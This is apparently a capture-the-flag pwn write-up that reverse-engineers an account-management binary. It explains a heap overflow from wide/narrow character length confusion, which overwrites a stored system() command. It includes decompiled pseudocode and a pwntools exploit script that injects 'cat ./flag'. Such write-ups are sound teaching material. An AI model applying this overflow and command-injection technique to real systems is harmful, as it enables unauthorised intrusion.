# Account

- Category: Pwn 
- Points: 100? (or 150)

## Challenge Description:
[Challenge Description]

## Files Attached:
[If any, list them here - paste source code but link binaries]

## Solution:
Note: this was solved after the CTF

### Tools used:
gbd, ida, pwntools

We're given a binary that has functionality to create/read/update/delete accounts, as well as a way to run a command (also saved in a variable and by default is `cat ./banner`) on the system. Account data as well as the command variable is stored in a 4KB page on the heap. the page is created and maintained by `sub_1c50` (at `0x50b0`), and items are allocated in this page by `sub_1d30`.

When an account is created, the following data is stored a struct as shown below:
```c
struct account // sizeof=0x18
00000000 {
00000000     bool is_char; // account data can be either regular characters or "wide characters" which are 2 byte characters
00000001     bool acc_id;
00000002     // padding byte
00000003     // padding byte
00000004     // padding byte
00000005     // padding byte
00000006     // padding byte
00000007     // padding byte
00000008     __int64 data; // ptr to data
00000010     __int64 c; // ignore
00000018 };
```

`sub_1410` contains the logic for account creation: (error checking removed)
```c
int sub_1410(bool is_char, char *data) {

    int len_data;

    if (is_char) len_data = strlen(data);
    else len_data = 2 * (sub_2260(data) + 1) // where sub_2260 is a custom strlen function

    // notice that 2 structures are allocated on the heap back-to-back
    account = sub_1d30(24); // see struct above
    account_data = sub_1d30(len_data);
    // ..
    if (is_char) strcpy(account_data, data);
    else sub_22e0(account_data, data); // sub_22e0 is custom wstrcpy function

    // add account block ptr to account_list
}
```

In `sub_1990`, where account details are updated, we notice the following logic (psuedocode below, only relevant parts included):
```c
int sub_1990(bool is_char, int accountid, char *data){
    int sizeof_data;
    account acc = account_list[accountid]; // defn: account account_list[16], is a global
    
    // find number of bytes currently allocated for the account's data
    if (acc->is_char) sizeof_data = strlen(acc->data) + 1; // nullbyte is not 
    else sizeof_data = 2*(sub_2260(acc->data)+1); // sub_2260 is a custom wstrlen function

    if (!is_char) { // if user declares incoming data as wchars
        if (2* (sub_2260(data)) < sizeof_data) {
            sub_22E0(acc->data, data); // custom wstrcpy
            acc->is_char = false;
        }
    } else {
        strcpy(acc->data, data);
        acc->is_char = true;
    }
    sub_1770(acc); // print account data
}
```

Lastly, there's `sub_1c00`, which checks if the default command has been loaded in heap (loading it if has not been loaded) and runs `system(command)`

So, the flow is something like this:

Allocate some account -> run `sub_1c00` to initialise the command variable --> Edit some data (overflowing into `command`) --> run `sub_1c00` again with a command of your choice (in the case of this environment, `cat ./flag`)

This is how we achieve command injection:

1. Allocate regular char account with amount of even number-length data
2. Allocate regular char account with some data ()
3. Call `sub_1c00` to allocate `command` onto the heap
4. Update the first account, but with "wide char" data. This causes `len_data` to return a length of 1 longer than the actual string stored, allowing (even_number/2) length wide character to be given and still be valid. This has the added consequence of setting the second account type as wide char (since the first bit is `is_char`, and the overflow causes `sub_22e0` to write a 0 where the next account's `is_char` is stored)
5. Update the second account with "regular char" data. Since this account is currently marked as "wide char", the `len_data` received would be `2*(len(original_data)+1)` (due to how `sub_2260` determines the end of the wchar string, as long as the first byte is 0 and the second is non-zero, it will assume it hit the end of the wchar string). As such, we can now override the `command` that is right at the end of this data segment
6. Call `sub_1c00` again (this time with the injected command) to print the flag

| Before Step 5 | After Step 5 |
| --- | --- |
| ![](./heap_acc2.png) | ![](./heap_acc2_after.png) |

The final solve script looks something like this (refer below for command tree parsing):
```py
from pwn import *
p = process("./account")

pause()
input = bytes([0,1]) + b"A"*12

p.send(input)
pause()
input = bytes([0,1]) + b"a"*10
p.send(input)
pause()
p.send(b"\xff")
pause()
input = bytes([2,0,0]) + b"\x0b\x00"*6
p.send(input)
pause()
input = bytes([2,1,0])  + b"B"*9 + b'\x00'*2+ b"cat ./flag" + b'\x00\x00'
p.send(input)
pause()
p.send(b"\xff")
p.interactive()
```


## Flag

![](./solve.png)


## Command tree
```c
__int64 __fastcall loop_prog(char (*input)[100], unsigned int input_len)
{
  int command; // [rsp+Ch] [rbp-54h]
  char retval_create_account; // [rsp+2Fh] [rbp-31h]
  char retval_destroy_account; // [rsp+3Fh] [rbp-21h]
  char retval_update_account; // [rsp+3Fh] [rbp-21h]
  char retval_print_account; // [rsp+3Fh] [rbp-21h]
  char retval_destroy_accountc; // [rsp+3Fh] [rbp-21h]

  if ( !input_len )
    exit(255);
  command = (*input)[0];
  if ( (*input)[0] )
  {
    switch ( command )
    {
      case 1: // command == 0x01
        if ( input_len != 2 )
          goto LABEL_20;
        retval_destroy_account = destroy_account((*input)[1]);// // acc_id
        printf("%c", (unsigned int)retval_destroy_account);
        return (unsigned int)retval_destroy_account;
      case 2:
        if ( input_len < 4 )
          goto LABEL_20;
        retval_update_account = update_account((*input)[2], (*input)[1], &(*input)[3]);// is_char, acc_id, data
        printf("%c", (unsigned int)retval_update_account);
        return (unsigned int)retval_update_account;
      case 3:
        if ( input_len != 2 )
        {
LABEL_20:
          fprintf(stderr, "invalid packet length\n");
          return (unsigned int)-1;
        }
        retval_print_account = print_account((*input)[1]);// acc_id
        printf("%c", (unsigned int)retval_print_account);
        return (unsigned int)retval_print_account;
      case 255:                                 // 0xff
        if ( input_len == 1 )
        {
          retval_destroy_accountc = trigger_system();// no input
          printf("%c", (unsigned int)retval_destroy_accountc);
          return (unsigned int)retval_destroy_accountc;
        }
        goto LABEL_20;
      default:
        fprintf(stderr, "invalid call_number\n");
        exit(255);
    }
  }
  else // command == 0x00
  {
    if ( input_len < 3 )
      goto LABEL_20;
    retval_create_account = createacc((*input)[1], &(*input)[2]);// is_char, data
    printf("%c", (unsigned int)retval_create_account);
    return (unsigned int)retval_create_account;
  }
}
```